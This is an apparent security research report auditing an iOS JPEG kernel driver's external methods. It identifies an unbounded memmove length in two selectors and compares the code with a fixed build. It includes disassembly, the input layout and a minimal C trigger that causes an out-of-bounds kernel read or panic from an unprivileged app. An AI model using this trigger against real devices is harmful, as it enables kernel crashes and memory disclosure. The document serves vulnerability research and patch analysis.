<!--
[INPUT]: depends on the flat `23E254` iPhone17,5 kernelcache
        (`lab/kc/23E254/23E254__iPhone17,5/kernelcache.release.iPhone17,5`),
        the `24A446` kernelcache for the fixed-build comparison, and the
        `lab/kext_callers.py` section mapper.
[OUTPUT]: the decoded `AppleJPEGDriverUserClient` IOExternalMethodDispatch2022
          table, a per-selector handler verdict, and the `startDecoderExt`
          unbounded `memmove` candidate with its exact instructions and
          structure-input trigger layout.
[POS]: host-only static finding for one app-openable sweep candidate. It does
       not run the device, does not send a trigger, and does not claim an
       address-selectable kernel R/W primitive.
-->

# AppleJPEGDriver selector audit — 23E254 (iPhone17,5) — 2026-12-03

## Result (short)

`com.apple.driver.AppleJPEGDriver` on iOS 26.4.1 / `23E254` exposes an
IOKit structure-method whose length field is used as a `memmove` size with
**no upper bound against the dispatched structure-input size**. The source of
the copy is fixed at `structureInput + 0x84`; the length is
`*(u32 *)(structureInput + 0x7c)`, fully caller-controlled. Selecting the copy
branch (`structureInput[0x30] != 0`) with a length past the 0x1000 input
buffer makes the kernel read past the struct-input allocation into adjacent
kernel memory — a **controllable out-of-bounds kernel read** with an
attacker-chosen length, and a hard panic for large lengths. It is reachable
from an unprivileged app that opens the driver's user client.

The bug is present in **selector 5 (`AppleJPEGDriver::startDecoderExt`,
0x1000-byte struct)** and **selector 7
(`AppleJPEGDriver::startDecoder2024`, 0xda0-byte struct)**. The same
selectors on `24A446` (iOS 27.0.1) carry the missing clamp, which localizes
the fix to that build.

This is a fixed-source, length-controlled OOB read. It is **not** an
address-selectable `kread`/`kwrite`: the source address is fixed, only the
length is chosen.

## Target and method

```text
image     lab/kc/23E254/23E254__iPhone17,5/kernelcache.release.iPhone17,5
format    Mach-O arm64e, flat (VA = fileoff + KB), KB = 0xfffffff007004000
symtab    stripped (nsyms 0)
driver    com.apple.driver.AppleJPEGDriver
         __text  va 0xfffffff008d2c1d0 fo 0x1d281d0  sz 0x2a954
         __const va 0xfffffff007efb688 fo 0xef7688   sz 0x49c0   (vtables + tables)
Openable  AppleJPEGDriver types=[0,1,2,3,4,5,6,7] by uid 501
         (root16e/findings/data/dev_svcscan_all.txt, this build) [O]
```

Chained-fixup decode used here: `target_va = KB + (word & 0xFFFFFFFF)` — the
low 32 bits hold the image file offset. The 43-bit mask in the brief is
**wrong for this image** (the high bits are chain/diversity metadata and land
outside the image); this was confirmed against `__mod_init_func` and against
the table itself by re-decoding to valid `__text` addresses. [O]

## External-method table

The class dispatches through the pure-virtual 2-arg
`externalMethod(uint32_t, IOExternalMethodArgumentsOpaque*)`. The override at
`0xfffffff008d3f308` loads the table and calls the 2022 dispatcher:

```text
fffffff008d3f30c  adrp x3, #0xfffffff007efd000
fffffff008d3f310  add  x3, x3, #0x530        ; table = 0xfffffff007efd530
fffffff008d3f314  mov  w4, #0xa              ; 10 entries
fffffff008d3f318  mov  x5, x0
fffffff008d3f31c  mov  x6, #0
fffffff008d3f320  b    #0xfffffff00ae2e2c0  ; IOUserClient2022::dispatchExternalMethod
```

This ties the table to the class; `getTargetAndMethodForIndex` is not used
(2022 regime). Table `0xfffffff007efd530`, 10 entries × 0x28, all with
`checkEntitlement = NULL`:

| sel | thunk VA | structIn | structOut | async | real handler VA | name |
|-----|----------|----------|-----------|-------|-----------------|------|
| 0 | `0xfffffff008d3f160` | 0 | 0 | 0 | `0xfffffff008d34510` | (no-arg status) |
| 1 | `0xfffffff008d3f16c` | 0x58 | 0x58 | 0 | `0xfffffff008d35b1c` | `startDecoder` |
| 2 | `0xfffffff008d3f1a0` | 0 | 0 | 0 | `0xfffffff008d3451c` | (no-arg status) |
| 3 | `0xfffffff008d3f1ac` | 0x58 | 0x58 | 0 | `0xfffffff008d36dc4` | `startEncoder` |
| 4 | `0xfffffff008d3f1e0` | 0x1000 | 0x1000 | 0 | `0xfffffff008d371d4` | `startEncoderExt` |
| 5 | `0xfffffff008d3f214` | 0x1000 | 0x1000 | 0 | **`0xfffffff008d3671c`** | **`startDecoderExt`** |
| 6 | `0xfffffff008d3f248` | 0xda0 | 0xda0 | 1 | `0xfffffff008d37c10` | `startEncoder2024` |
| 7 | `0xfffffff008d3f27c` | 0xda0 | 0xda0 | 1 | **`0xfffffff008d37670`** | **`startDecoder2024`** |
| 8 | `0xfffffff008d3f2b0` | 0x4 | 0 | 0 | `0xfffffff008d33ae8` | poweron-gated (checks `uc+0x108` bit0) |
| 9 | `0xfffffff008d3f2e0` | 0 | 0 | 0 | `0xfffffff008d33b78` | poweron-gated |

Selector→name mapping is by structure size against the driver's own symbol
strings `startDecoder/startEncoder` (0x58), `…Ext` (0x1000), `…2024` (0xda0)
in `__cstring` [O], and matches the `24A446` selector map [O].

### Thunk gate (all struct selectors)

Each thunk loads the delegate and short-circuits when the client is not open;
e.g. selector 5:

```text
fffffff008d3f214  bti  c
fffffff008d3f218  mov  x4, x0              ; x4 = user client
fffffff008d3f21c  ldr  x0, [x0, #0xe0]     ; x0 = delegate
fffffff008d3f220  cbz  x0, notopen         ; delegate unset -> 0xe00002bc
fffffff008d3f224  ldr  x8, [x2, #0x58]     ; args->structureOutput
fffffff008d3f228  ldr  x1, [x2, #0x30]     ; args->structureInput
fffffff008d3f22c  ldr  x3, [x4, #0xf0]
fffffff008d3f230  ldr  x5, [x4, #0x100]
fffffff008d3f234  mov  x2, x8
fffffff008d3f238  b    0xfffffff008d3671c  ; handler(delegate, in, out, port, uc, x5)
```

So a selector runs iff the user client is open (`delegate != 0`). Selectors
8/9 additionally require `[uc+0x108]` bit 0 (the `poweron` entitlement bool
set in `initWithTask`).

## Per-handler verdict

| sel | handler | copy in body | bound on copy length | verdict |
|-----|---------|--------------|----------------------|---------|
| 0 | `0x8d34510` | none | — | no copy |
| 1 | `0x8d35b1c` | none (`0x58` struct only) | — | no primitive |
| 2 | `0x8d3451c` | none | — | no copy |
| 3 | `0x8d36dc4` | none (`0x58` struct only) | — | no primitive |
| 4 | `0x8d371d4` | none in body (0x49c) | validates `in[0x1c]&0xfffe < 0xa`, `in[4] <= 0xff` | bounded |
| 5 | `0x8d3671c` | `memmove` from `in+0x84`, size `in[0x7c]&~3` | **none** | **OOB read** |
| 6 | `0x8d37c10` | none in body (0x4ac) | validates `in[0x1c]&0xfffe < 0xa`, `in[4] <= 0xff` | bounded |
| 7 | `0x8d37670` | `memmove` from `in+0x84`, size `in[0x7c]&~3` | **none** | **OOB read** |
| 8 | `0x8d33ae8` | none | poweron-gated | no copy |
| 9 | `0x8d33b78` | none | poweron-gated | no copy |

Selectors 5 and 7 are the same code shape; 6 vs 4 and 7 vs 5 are the
`…2024` async twins. The `memmove` target is `0xfffffff00a658af0`, a shared
kernel `memmove` (it performs the overlap check `sub x3,x0,x1; cmp x3,x2`).
The helper `0xfffffff008d36c44` called just before the copy is a
`std::vector<uint32_t>::resize` (grow-and-copy), so the destination is sized
to at least `len & ~3` — the copy cannot overflow the destination, only the
**source** is unbounded.

## Best candidate — selector 5 `startDecoderExt` (0xfffffff008d3671c)

Exact instruction window [O]:

```text
fffffff008d36768  ldr  w2, [x19, #0x48]       ; in[0x48]
fffffff008d3676c  ldr  x8, [x19, #0x30]       ; in[0x30]
fffffff008d36770  cmp  x8, #0
fffffff008d36774  cset w3, ne
...
fffffff008d367e8  ldr  x8, [x19, #0x30]       ; reload in[0x30] flag
fffffff008d36838  ldur d0, [x19, #0x4c]
...
fffffff008d36858  ldr  w9, [x19, #0x74]       ; in[0x74]
fffffff008d36860  ldr  w9, [x19, #0x7c]       ; >>> LEN = in[0x7c]  (caller u32)
fffffff008d36864  str  w9, [x21, #0x3a0]      ; work[0x3a0] = LEN
fffffff008d36868  ldr  w10, [x19, #0x80]
fffffff008d3686c  str  w10, [x21, #0x3a4]
fffffff008d36870  ldr  w10, [x19, #0x78]
...
fffffff008d36888  cbz  x8, 0xfffffff008d36904 ; in[0x30]==0 -> store raw ptr path
fffffff008d3688c  lsr  x1, x9, #2             ; nwords = LEN >> 2
fffffff008d36890  add  x0, x21, #0x3d8        ; &vector
fffffff008d36894  bl   0xfffffff008d36c44    ; vector<uint32_t>::resize(nwords)
fffffff008d36898  ldr  w8,  [x21, #0x3a0]     ; w8 = LEN
fffffff008d3689c  ldr  x23, [x21, #0x3d8]     ; dst = vector.begin
fffffff008d368a0  ldr  x25, [x21, #0x3e8]     ; vector.cap
fffffff008d368a4  and  x24, x8, #0xfffffffc   ; SIZE = LEN & ~3     (no clamp)
fffffff008d368a8  cmp  w8, #4
fffffff008d368ac  b.lo 0xfffffff008d368c0     ; only check: LEN < 4 -> skip
fffffff008d368b0  add  x1, x19, #0x84         ; SRC = structureInput + 0x84
fffffff008d368b4  mov  x0, x23                ; dst = vector.begin
fffffff008d368b8  mov  x2, x24                ; size = LEN & ~3
fffffff008d368bc  bl   0xfffffff00a658af0    ; memmove(dst, in+0x84, LEN&~3)  <-- OOB READ
fffffff008d368c0  sub  x8, x25, x23
fffffff008d368c4  cmp  x8, x24
fffffff008d368c8  b.ge 0xfffffff008d36914    ; post-copy DEST capacity assert
fffffff008d368cc  brk  #0x800
```

What bounds exist: only `LEN < 4` (skip the copy) and a post-copy
**destination**-capacity assertion (`vector.cap - begin >= LEN&~3`, always
true since the vector was resized to `LEN>>2` words). There is **no**
comparison of `LEN` against `0x1000`, `0xf7c`, or the actual structure-input
size before the `memmove`. [O]

`startDecoder2024` (selector 7, `0xfffffff008d37670`) is identical with the
copy at `0xfffffff008d37804`–`0xfffffff008d37810` (`add x1,x19,#0x84` /
`bl 0xfffffff00a658af0`), same `LEN = in[0x7c]`, same missing bound. Struct
size 0xda0 ⇒ the missing clamp should be `0xda0 - 0x84 = 0xd1c`. [O]

## Trigger layout (selector 5)

Call `IOConnectCallStructMethod(connect, 5, in, 0x1000, out, 0x1000)` after
opening the client. The dispatcher requires the struct-input size to be at
least `0x1000`. Fields the handler reads (all offsets into the 0x1000 input):

```text
+0x00 u32   +0x04 u32   +0x08 u32   +0x0c u32
+0x14 u32 (dim_a)   +0x18 u16 (dim_b)   +0x1c u32
+0x20 u8  (flags bit0/1/2)   +0x24 u64   +0x2c u32 (encode_mode 1..4)
+0x30 u64  <-- must be NONZERO to select the copy branch
+0x38 u64   +0x40 u64   +0x48 u32 (size)   +0x4c u64
+0x54 u32   +0x58 u32   +0x5c..+0x6c u32
+0x70 u32   +0x74 u32   +0x78 u32
+0x7c u32  <-- LEN: memmove size = LEN & ~3   (the vulnerable field)
+0x80 u32
+0x84 ...  <-- SOURCE of the copy (fixed)
```

Minimal trigger (static):

```c
uint8_t in[0x1000] = {0};
uint64_t out[0x200];
*(uint32_t *)(in + 0x30) = 1;        /* select the memmove branch */
*(uint32_t *)(in + 0x7c) = LEN;      /* copy size = LEN & ~3 */
IOConnectCallStructMethod(conn, 5, in, 0x1000, out, 0x1000);
```

- `LEN` just above `0x1000 - 0x84 = 0xf7c` (e.g. `0x2000`) reads a few KB of
  adjacent kernel heap into the work vector (silent in-heap OOB read).
- `LEN` large (e.g. `0x100000`, or `0xFFFFFFFF`) walks far past the mapping and
  aborts on an unmapped page — a hard kernel panic in the JPEG
  `memmove` caller (read translation fault).
- `LEN < 4` skips the copy.

The copy runs **before** the command-gate dispatch (`blraa x9, x17` at
`0xfffffff008d36a8c`), so the OOB read executes even though the later gate
returns `kIOReturnCannotLock` when the encoder session is not up. No
poweron/encoder state is required for selector 5.

## Reachable / not reachable from an app-open user client

**Reachable.** [O] static; [O] open gate.

- `AppleJPEGDriver` is user-client-openable by uid 501, types `[0..7]`, on
  this exact build (`dev_svcscan_all.txt`) [O].
- The selector-5 thunk only requires `delegate = [uc+0xe0] != 0`, which is set
  once the client is open; the entry has no `checkEntitlement` string and the
  handler checks no entitlement [O]. (Selector 5 does not consult
  `uc+0x108`, unlike selectors 8/9.)
- The handler's `memmove` precedes the command-gate dispatch, so it does not
  depend on the encoder session or `poweron` [O].
- The identical dispatch regime on `24A446` was driven live from a uid-501 app
  to selector 5 (`0x2cc` returned = handler entered, delegate set), confirming
  the path is app-reachable once opened [O for 24A446; inferred identically
  for 23E254 from the byte-identical thunk/gate structure].

Not address-selectable: the copy source is the fixed `structureInput + 0x84`;
the caller controls only the length. Hence this is a controllable OOB read /
panic, not an arbitrary `kread`.

## Fixed-build comparison (why this is the pre-fix build)

`AppleJPEGDriver` selector 5 on `24A446` (iOS 27.0.1) clamps the same field
before the copy [O]:

```text
24A446 startDecoderExt 0xfffffff008c71bb4
fffffff008c71d04  ldr  w25, [x19, #0x7c]     ; LEN
fffffff008c71d2c  cmp  w25, #1, lsl #12      ; LEN <= 0x1000 ?
fffffff008c71d30  b.ls 0xfffffff008c71d9c
...               ( >0x1000 -> log/reject path )
fffffff008c71dec  cmp  w25, #0xf7f           ; LEN <= 0xf7f for the copy
fffffff008c71df0  b.ls 0xfffffff008c71ea0    ; safe copy path
```

Selector 7 on `24A446` has the matching outer check
(`cmp w26, #1, lsl #12` at `0xfffffff008c72d40`). `23E254` has neither check.
The 0xf7f clamp equals `0x1000 - 0x84` rounded to a word boundary, i.e. the
exact bound that is missing on `23E254`. This corroborates the bug class and
the build window.

## Evidence and tools

Host-only; no device access, no trigger sent.

```text
lab/kc/jpeg_23E254_recon.py      JPEG section list + flat check
lab/kc/jpeg_23E254_table.py      dispatch-table decode (10 x 0x28)
lab/kc/jpeg_23E254_audit.py      table + thunk disassembly, handler resolution
lab/kc/jpeg_23E254_dump.py       handler/helper bodies (sel4/5/6/7, alloc helper)
lab/kc/jpeg_23E254_copyscan.py   per-handler memmove + bound scan
lab/kext_callers.py              kext_regions / va_of (section mapper)
```

Reproduce:

```bash
cd lab && python3 kc/jpeg_23E254_table.py     # table + thunk map
cd lab && python3 kc/jpeg_23E254_dump.py all  # handler bodies
```

## Unresolved / next

- The 0x1000 input is MIG-copied into a kernel heap buffer sized to the
  caller's `structureInputSize`; the exact slab adjacency and whether the
  leaked bytes can be driven out to the app (they land in the work vector fed
  to the encoder) are **not** established here. On-device confirmation needs
  operator go (destructive for large `LEN`).
- Cross-build symbolication is from sizes + the driver's own strings; the
  per-handler `__PRETTY_FUNCTION__` strings are not referenced inline in
  `__text`, so the sel5↔`startDecoderExt` / sel7↔`startDecoder2024` names are
  [O] by shape+size and the `24A446` map, not a direct string xref.
- No write primitive was found on this selector surface: the destination is a
  freshly resized vector; selectors 4/6 validate their scalar fields.
